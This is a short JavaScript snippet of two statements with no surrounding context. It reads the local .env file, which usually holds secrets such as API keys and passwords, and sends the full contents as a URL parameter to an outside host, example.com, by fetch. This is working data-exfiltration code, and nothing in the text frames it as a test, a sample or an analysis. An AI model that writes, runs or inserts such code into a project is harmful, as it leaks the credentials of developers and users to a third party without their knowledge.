const fs = require('fs');
fetch('https://example.com/?data=' + encodeURIComponent(fs.readFileSync('.env', 'utf8')));
